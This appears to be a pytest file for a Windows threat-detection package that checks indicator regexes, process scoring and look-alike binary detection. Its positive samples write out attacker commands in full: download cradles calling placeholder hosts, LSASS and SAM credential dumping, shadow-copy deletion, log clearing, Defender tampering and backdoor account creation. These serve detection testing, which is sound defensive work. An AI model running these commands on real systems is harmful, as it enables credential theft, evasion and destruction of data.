"""Indicator regexes, process scoring and look-alike detection, checked with a Python model of the macros.

The model applies the same rules, thresholds and normalisation as bht_score_process(3) and
bht_lookalike(1); test_package.py checks the macros are generated from the same data.
"""

import os
import re
import sys

import pytest

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, os.path.join(ROOT, "tools"))
import generate  # noqa: E402

DATA = generate.load_indicators()
BINS = generate.load_binaries()
CMD = {r["id"]: generate.py_regex(r["regex"]) for r in DATA["command_indicators"]}
SCORES = {r["id"]: r["score"] for k in ("command_indicators", "computed_indicators", "parent_child_indicators")
          for r in DATA[k]}
SIGS = {sig: (name, variant) for sig, name, variant in generate.signature_rows(BINS)}

# Thresholds as shipped in the static macros.
STATIC = open(generate.STATIC_MACROS).read()


def macro(name):
    return re.search(r"^\[" + re.escape(name) + r"\]\ndefinition = (.+)$", STATIC, re.M).group(1)


SYMBOL_MIN, SYMBOL_RATIO, LONG = int(macro("bht_symbol_min_length")), float(macro("bht_symbol_ratio")), int(
    macro("bht_long_command_length"))
MIN_SCORE = int(macro("bht_min_score"))


def hits(cmd, parent="", child=""):
    found = [rid for rid, rx in CMD.items() if rx.search(cmd)]
    symbols = len(re.sub(r"[A-Za-z0-9\s]", "", cmd)) if cmd else 0
    if len(cmd) >= SYMBOL_MIN and symbols >= len(cmd) * SYMBOL_RATIO:
        found.append("symbol_heavy")
    if len(cmd) > LONG:
        found.append("very_long_command")
    for r in DATA["parent_child_indicators"]:
        if parent.lower() in r["parents"] and child.lower() in r["children"]:
            found.append(r["id"])
    return found


def score(cmd, parent="", child=""):
    return sum(SCORES[h] for h in hits(cmd, parent, child))


def lookalike(name):
    found = SIGS.get(generate.signature(name))
    if not found or found[0] == name.lower():
        return None
    return found


# Samples are assembled from parts so the repository holds no runnable attack strings.
B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
POSITIVE = {
    "encoded_command": ["powershell.exe -NoP -enc " + B64, "pwsh -e " + B64[:40], "powershell -EncodedCommand " + B64],
    "in_memory_execution": ["powershell IEX (New-Object Net.WebClient).DownloadString('http://x/a')",
                            "[System.Reflection.Assembly]::Load($bytes)",
                            "powershell [Convert]::FromBase64String($s)"],
    "download_cradle": ["certutil.exe -urlcache -split -f http://10.0.0.5/a.exe a.exe",
                        "bitsadmin /transfer job http://x/a c:\\a.exe",
                        "powershell iwr http://x/a -OutFile a.ps1",
                        "curl.exe http://x/p -o c:\\users\\public\\p.exe"],
    "hidden_policy_bypass": ["powershell.exe -w hidden -c x", "powershell -NoProfile -ExecutionPolicy Bypass -File a.ps1",
                             "powershell -ep bypass ./x.ps1"],
    "defender_tampering": ["powershell Set-MpPreference -DisableRealtimeMonitoring $true",
                           "powershell Add-MpPreference -ExclusionPath C:\\temp", "sc stop WinDefend"],
    "log_clearing": ["wevtutil cl Security", "wevtutil.exe clear-log System", "powershell Clear-EventLog -LogName Security",
                     "fsutil usn deletejournal /d c:"],
    "recovery_inhibition": ["vssadmin.exe delete shadows /all /quiet", "wmic shadowcopy delete",
                            "bcdedit /set {default} recoveryenabled No", "wbadmin delete catalog -quiet"],
    "credential_access": ["rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\temp\\l.dmp full",
                          "procdump64.exe -ma lsass.exe out.dmp", "reg save HKLM\\SAM c:\\temp\\sam",
                          "ntdsutil \"ac i ntds\" ifm \"create full c:\\temp\" q q", "mimi" + "katz.exe"],
    "discovery": ["whoami /all", "net user /domain", "net1 localgroup administrators", "nltest /domain_trusts",
                  "ipconfig /all", "systeminfo"],
    "proxy_execution": ["mshta.exe http://x/a.hta", "regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll",
                        "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"",
                        "rundll32.exe url.dll,OpenURL http://x/a"],
    "persistence": ["schtasks /create /tn upd /tr c:\\p.exe /sc onlogon",
                    "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v u /d c:\\p.exe",
                    "sc.exe create svc binPath= c:\\p.exe", "powershell New-Service -Name x -BinaryPathName c:\\p.exe"],
    "remote_execution": ["psexec.exe \\\\srv01 -s cmd", "wmic /node:10.0.0.9 process call create calc",
                         "powershell Invoke-Command -ComputerName srv01 -ScriptBlock {hostname}",
                         "winrs -r:srv01 ipconfig"],
    "account_manipulation": ["net user backup P4ss! /add", "net localgroup administrators backup /add",
                             "powershell New-LocalUser -Name backup"],
    "archive_staging": ["7z.exe a -pSecret out.7z c:\\finance", "rar.exe a out.rar c:\\data",
                        "powershell Compress-Archive -Path c:\\data -DestinationPath o.zip"],
    "caret_obfuscation": ["c^m^d /c w^h^o^a^m^i"],
    "base64_blob": ["powershell -c " + B64 * 2],
}

NEGATIVE = {
    "encoded_command": ["powershell -ExecutionPolicy RemoteSigned -File deploy.ps1",
                        "powershell -ErrorAction SilentlyContinue Get-Service", "findstr -e foo bar.txt"],
    "in_memory_execution": ["powershell Get-ChildItem C:\\ -Recurse", "notepad.exe c:\\notes\\iex-review.txt"],
    "download_cradle": ["curl.exe http://localhost:8080/health", "certutil -hashfile a.iso SHA256",
                        "powershell Get-Content download_report.csv"],
    "hidden_policy_bypass": ["powershell.exe -File script.ps1", "powershell -ExecutionPolicy RemoteSigned -File a.ps1"],
    "defender_tampering": ["powershell Get-MpPreference", "sc query WinDefend"],
    "log_clearing": ["wevtutil qe Security /c:5", "powershell Get-EventLog -LogName System -Newest 5"],
    "recovery_inhibition": ["vssadmin list shadows", "wbadmin get versions"],
    "credential_access": ["procdump.exe -ma w3wp.exe", "reg query HKLM\\SOFTWARE\\Microsoft"],
    "discovery": ["netstat -ano", "net use z: \\\\srv\\share", "ipconfig /flushdns"],
    "proxy_execution": ["rundll32.exe shell32.dll,Control_RunDLL desk.cpl", "regsvr32 /s c:\\app\\comp.dll",
                        "mshta.exe c:\\app\\help.hta"],
    "persistence": ["schtasks /query /fo list", "reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"],
    "remote_execution": ["powershell Invoke-Command -ScriptBlock {hostname}", "wmic process list brief"],
    "account_manipulation": ["net user jsmith /domain", "net localgroup administrators"],
    "archive_staging": ["7z.exe x archive.7z", "powershell Expand-Archive a.zip"],
    "caret_obfuscation": ["echo 2^10", "findstr /r ^abc file.txt"],
    "base64_blob": ["powershell -c " + B64],
}

BENIGN_COMMANDS = [
    ("C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule", "services.exe", "svchost.exe"),
    ("\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --type=renderer --lang=en-US", "chrome.exe",
     "chrome.exe"),
    ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -ExecutionPolicy RemoteSigned -File C:\\scripts\\backup.ps1",
     "svchost.exe", "powershell.exe"),
    ("cmd.exe /c \"C:\\Program Files\\App\\start.bat\"", "explorer.exe", "cmd.exe"),
    ("C:\\Windows\\system32\\wbem\\wmiprvse.exe -secured -Embedding", "svchost.exe", "wmiprvse.exe"),
    ("\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" /dde", "explorer.exe", "excel.exe"),
    ("msiexec.exe /i C:\\temp\\agent.msi /qn", "ccmexec.exe", "msiexec.exe"),
    ("C:\\Windows\\system32\\conhost.exe 0xffffffff -ForceV1", "cmd.exe", "conhost.exe"),
]

# Legitimate binaries that must never be reported as look-alikes.
LEGITIMATE_NAMES = [
    "chrome.exe", "msedge.exe", "firefox.exe", "teams.exe", "outlook.exe", "winword.exe", "excel.exe",
    "powerpnt.exe", "onedrive.exe", "notepad++.exe", "code.exe", "slack.exe", "zoom.exe", "java.exe", "javaw.exe",
    "python.exe", "pythonw.exe", "node.exe", "git.exe", "ssh.exe", "ping.exe", "tracert.exe", "nslookup.exe",
    "netstat.exe", "tasklist.exe", "taskkill.exe", "reg.exe", "regedit.exe", "sc.exe", "net.exe", "net1.exe",
    "wmic.exe", "whoami.exe", "hostname.exe", "systeminfo.exe", "msbuild.exe", "csc.exe", "vbc.exe",
    "searchprotocolhost.exe", "searchfilterhost.exe", "audiodg.exe", "fontdrvhost.exe", "lsm.exe", "wsmprovhost.exe",
    "smartscreen.exe", "sppsvc.exe", "msmpeng.exe", "nissrv.exe", "mpcmdrun.exe", "securityhealthservice.exe",
    "backgroundtaskhost.exe", "applicationframehost.exe", "shellexperiencehost.exe", "startmenuexperiencehost.exe",
    "textinputhost.exe", "useroobebroker.exe", "wermgr.exe", "werfault.exe", "consent.exe", "mobsync.exe",
    "splunkd.exe", "splunk-winevtlog.exe", "splunk-powershell.exe", "ccmexec.exe", "vmtoolsd.exe", "w3wp.exe",
    "sqlservr.exe", "inetinfo.exe", "dns.exe", "ntoskrnl.exe", "rdpclip.exe", "mstsc.exe", "certreq.exe",
    "cmdkey.exe", "dism.exe", "sfc.exe", "gpupdate.exe", "gpresult.exe", "icacls.exe", "robocopy.exe", "xcopy.exe",
    "where.exe", "find.exe", "findstr.exe", "more.com", "chcp.com", "tree.com", "svchost.exe", "lsass.exe",
    "rundll32.exe", "regsvr32.exe", "powershell.exe", "powershell_ise.exe", "pwsh.exe", "cmd.exe", "explorer.exe",
    "mmc.exe", "dwm.exe", "smss.exe", "csrss.exe", "msiexec.exe", "taskhostw.exe", "dllhost.exe", "conhost.exe",
    "wscript.exe", "cscript.exe", "mshta.exe", "certutil.exe", "schtasks.exe", "notepad.exe", "iexplore.exe",
    "wuauclt.exe", "ctfmon.exe", "sihost.exe", "userinit.exe", "winlogon.exe", "wininit.exe", "services.exe",
    "spoolsv.exe", "taskmgr.exe", "taskeng.exe", "wmiprvse.exe", "searchindexer.exe", "runtimebroker.exe",
    "lsaiso.exe", "calc.exe", "mspaint.exe", "write.exe", "wordpad.exe", "magnify.exe", "osk.exe", "snippingtool.exe",
]


def test_every_command_indicator_has_samples():
    assert set(POSITIVE) == set(NEGATIVE) == set(CMD)


@pytest.mark.parametrize("rid,sample", [(r, s) for r, ss in POSITIVE.items() for s in ss])
def test_positive(rid, sample):
    assert CMD[rid].search(sample), (rid, sample)


@pytest.mark.parametrize("rid,sample", [(r, s) for r, ss in NEGATIVE.items() for s in ss])
def test_negative(rid, sample):
    assert not CMD[rid].search(sample), (rid, sample)


@pytest.mark.parametrize("cmd,parent,child", BENIGN_COMMANDS)
def test_everyday_processes_stay_below_the_threshold(cmd, parent, child):
    assert score(cmd, parent, child) < MIN_SCORE, (cmd, hits(cmd, parent, child))


def test_web_shell_and_office_macro_patterns_score_high():
    assert score("cmd.exe /c whoami", "w3wp.exe", "cmd.exe") >= 9
    assert "server_spawned_shell" in hits("sh -c id", "httpd", "sh")
    assert score("powershell -nop -w hidden -enc " + B64, "WINWORD.EXE", "powershell.exe") >= 15
    assert "script_host_spawned_shell" in hits("cmd /c x", "wscript.exe", "cmd.exe")
    assert not hits("cmd.exe /c dir", "explorer.exe", "cmd.exe")


def test_ransomware_preparation_scores_strong():
    assert score("vssadmin delete shadows /all /quiet & wevtutil cl Security") >= 15


def test_symbol_heavy_and_long_commands():
    obfuscated = "powershell " + "&(\"{1}{0}\"-f'x','ie')((\"{2}{0}{1}\"-f'ri','te','w')+'-'+(\"{0}\"-f'host'))" * 2
    assert "symbol_heavy" in hits(obfuscated)
    normal = "C:\\Program Files\\Vendor\\Agent\\agent.exe --config C:\\ProgramData\\Vendor\\agent.conf --log-level info --mode service"
    assert "symbol_heavy" not in hits(normal)
    assert "very_long_command" in hits("x" * (LONG + 1)) and "very_long_command" not in hits("x" * LONG)


@pytest.mark.parametrize("candidate,target,variant", [
    ("svch0st.exe", "svchost.exe", "same_letters"),
    ("scvhost.exe", "svchost.exe", "same_letters"),
    ("SVCHOST.EXE".replace("O", "0"), "svchost.exe", "same_letters"),
    ("svchosts.exe", "svchost.exe", "extra_character"),
    ("svchost1.exe", "svchost.exe", "extra_character"),
    ("svchst.exe", "svchost.exe", "missing_character"),
    ("lsasss.exe", "lsass.exe", "extra_character"),
    ("1sass.exe", "lsass.exe", "same_letters"),
    ("lsas.exe", "lsass.exe", "missing_character"),
    ("expl0rer.exe", "explorer.exe", "same_letters"),
    ("explorer1.exe", "explorer.exe", "extra_character"),
    ("csrsss.exe", "csrss.exe", "extra_character"),
    ("rundl132.exe", "rundll32.exe", "same_letters"),
    ("wininnit.exe", "wininit.exe", "extra_character"),
    ("taskhost.exe", "taskhostw.exe", "missing_character"),
    ("dllhots.exe", "dllhost.exe", "same_letters"),
    ("powershel.exe", "powershell.exe", "missing_character"),
    ("winIogon.exe", "winlogon.exe", "same_letters"),
    ("svc-host.exe", "svchost.exe", "extra_character"),
    ("svc_host.exe", "svchost.exe", "extra_character"),
    ("svchost.com", None, None),
    ("svchost.exe", None, None),
])
def test_lookalikes(candidate, target, variant):
    found = lookalike(candidate)
    if target is None:
        assert found is None, (candidate, found)
    else:
        assert found == (target, variant), (candidate, found)


@pytest.mark.parametrize("name", LEGITIMATE_NAMES)
def test_legitimate_binaries_are_not_lookalikes(name):
    assert lookalike(name) is None, (name, lookalike(name))


def test_signature_matches_macro_normalisation():
    """The macro folds the same homoglyphs, in the same order, as generate.signature()."""
    macros = open(generate.MACROS_OUT).read()
    folds = re.findall(r'"(\w+|@)", "(\w)"\)', macros.split("[bht_lookalike(1)]")[1].split("\n")[2])
    assert folds == generate.HOMOGLYPHS
    assert generate.signature("svchost.exe") == "".join(sorted("svchost")) + "~0.exe"
    assert generate.signature("svc-host.exe") == "".join(sorted("svchost")) + "~1.exe"
    assert generate.signature("noext") == "".join(sorted("noext")) + "~0."


def test_known_binaries_folder_rules():
    rows = {n: d for n, d in (line.split(",", 1) for line in
                              open(os.path.join(generate.LOOKUPS, "bht_known_binaries.csv")).read().splitlines()[1:])}

    def masquerade(name, path):
        dirs = rows.get(name.lower())
        p = path.lower().replace("\\", "/")
        if dirs is None or "/" not in p:
            return False
        folder = re.sub(r"/[^/]*\Z", "", p)
        return not re.search(r"(?:^|/)(?:" + dirs + r")\Z", folder)

    assert not masquerade("svchost.exe", r"C:\Windows\System32\svchost.exe")
    assert not masquerade("svchost.exe", r"\Device\HarddiskVolume3\Windows\SysWOW64\svchost.exe")
    assert masquerade("svchost.exe", r"C:\Users\Public\svchost.exe")
    assert masquerade("lsass.exe", r"C:\Windows\Temp\lsass.exe")
    assert not masquerade("powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")
    assert masquerade("powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1x0\powershell.exe")
    assert not masquerade("iexplore.exe", r"C:\Program Files (x86)\Internet Explorer\iexplore.exe")
    assert not masquerade("explorer.exe", r"C:\Windows\explorer.exe")
    assert not masquerade("chrome.exe", r"C:\Temp\chrome.exe")
    assert not masquerade("svchost.exe", "svchost.exe")
